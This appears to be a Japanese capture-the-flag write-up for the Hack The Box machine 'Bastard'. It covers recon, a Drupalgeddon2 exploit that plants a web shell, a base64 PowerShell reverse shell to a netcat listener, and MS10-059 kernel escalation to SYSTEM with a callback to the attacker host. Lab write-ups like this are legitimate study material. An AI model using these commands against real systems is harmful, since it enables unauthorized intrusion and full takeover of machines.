# Bastard

| | |
|---|---|
| OS | Windows Server 2008 R2 |
| Difficulty | Medium |
| 攻略日 | 2022-09-04 |
| 主要テクニック | Drupal 7 (Drupalgeddon2) RCE / MS10-059 によるカーネル権限昇格 |

> 注記: OneNote上の表記は "Basterd" ですが、HTBの正式名は "Bastard" です。このページの画像は作成当時 imgur への外部リンクで記録していたため、本リポジトリには含まれていません（リンク切れの可能性あり）。

## Recon

### nmap

```
$ sudo nmap -sSVC 10.10.10.9
PORT      STATE SERVICE VERSION
80/tcp    open  http    Microsoft IIS httpd 7.5
|_http-generator: Drupal 7 (http://drupal.org)
135/tcp   open  msrpc   Microsoft Windows RPC
49154/tcp open  msrpc   Microsoft Windows RPC
```

IIS 7.5 上で Drupal 7 が動作。`robots.txt` に `CHANGELOG.txt` 等のDrupal標準ファイルが見える。

### whatweb

```
$ whatweb 10.10.10.9
Drupal, HTTPServer[Microsoft-IIS/7.5], JQuery, MetaGenerator[Drupal 7 ...]
```

## Foothold

### Drupal 7 RCE (Drupalgeddon2)

Drupal 7 の RCE を exploit-db で検索し、`41564`（Drupalgeddon2, CVE-2018-7600）を使用。PoCの対象パラメータを書き換える。

```php
$url = 'http://10.10.10.9';
$endpoint_path = '/rest';
$endpoint = 'rest_endpoint';
```

実行すると `user.json` / `session.json` が出力される。Cookieマネージャで `session.json` のセッションCookieをセットして再読込すると、作成済みアカウントの管理画面に入れる。PoCが設置したWebシェルに `cmd` パラメータでOSコマンドを渡す。

```
GET /dixuSOspsOUU.php?cmd=dir
```

> 補足: Drupalgeddon2 はフォームAPI配列キー (`#`プロパティ) の処理不備で認証なしRCE。CHANGELOG.txt でのバージョン特定→CVE照合が王道。

### リバースシェル

base64エンコードした PowerShell リバースシェルを `cmd` 経由で実行し、シェルを取得。

```
powershell -e JABjAGwAaQBlAG4AdAAgAD0A...  (PowerShell reverse shell / base64)
```

```
$ rlwrap nc -nlvp 1234
PS C:\inetpub\drupal-7.54>
```

`C:\Users\dimitris\Desktop\user.txt` を取得。

user flag: `<REDACTED>`

## Privilege Escalation

### OS情報の確認

```
systeminfo
Host Name:   BASTARD
OS Name:     Microsoft Windows Server 2008 R2 Datacenter
OS Version:  6.1.7600 N/A Build 7600
Hotfix(s):   N/A
```

Build 7600（SP未適用）で Hotfix が1つも当たっていない。カーネルエクスプロイトが通る典型的な状態。

### exploit suggester

```
$ python2 windows-exploit-suggester.py --database 2022-09-03-mssb.xls \
  --systeminfo basterd_systeminfo.txt
[+] windows version identified as 'Windows 2008 R2 64-bit'
[M] MS10-059 ...
```

MS10-059 (Chimichurri) を選択。

### MS10-059 で SYSTEM 昇格

[SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits) の MS10-059 バイナリを使用。impacket-smbserver でKaliにSMB共有を立て、Windowsから取得する。

```
# Kali
$ impacket-smbserver kali ./ -smb2support

# Windows
copy \\10.10.14.9\kali\MS10-059.exe MS-10-059.exe
```

nc で待ち受けてからエクスプロイトを実行（引数はKaliのIPとポート）。

```
$ rlwrap nc -nlvp 123
# Windows
.\MS-10-059.exe 10.10.14.9 123
```

SYSTEMシェルを取得。

```
whoami
nt authority\system
```

> 補足: Hotfixが空の古いWindowsはカーネルエクスプロイトが通る。`systeminfo`→windows-exploit-suggester でMS番号を特定する。

root flag: `<REDACTED>`

## Lessons Learned

- CMS（Drupal/WordPress等）は `CHANGELOG.txt` や generator メタでバージョンが割れると、既知CVEへ直結する。バージョン特定を最優先に。
- `systeminfo` の Hotfix 欄が空＝カーネルエクスプロイトが通る合図。windows-exploit-suggester でMS番号を特定。
- Windowsへのファイル転送は impacket-smbserver + `copy \\IP\share\file` が手堅い。
- PoCは多くの場合そのまま動かず、ターゲットURL・コールバック先など最小限のパラメータ改変が必要。
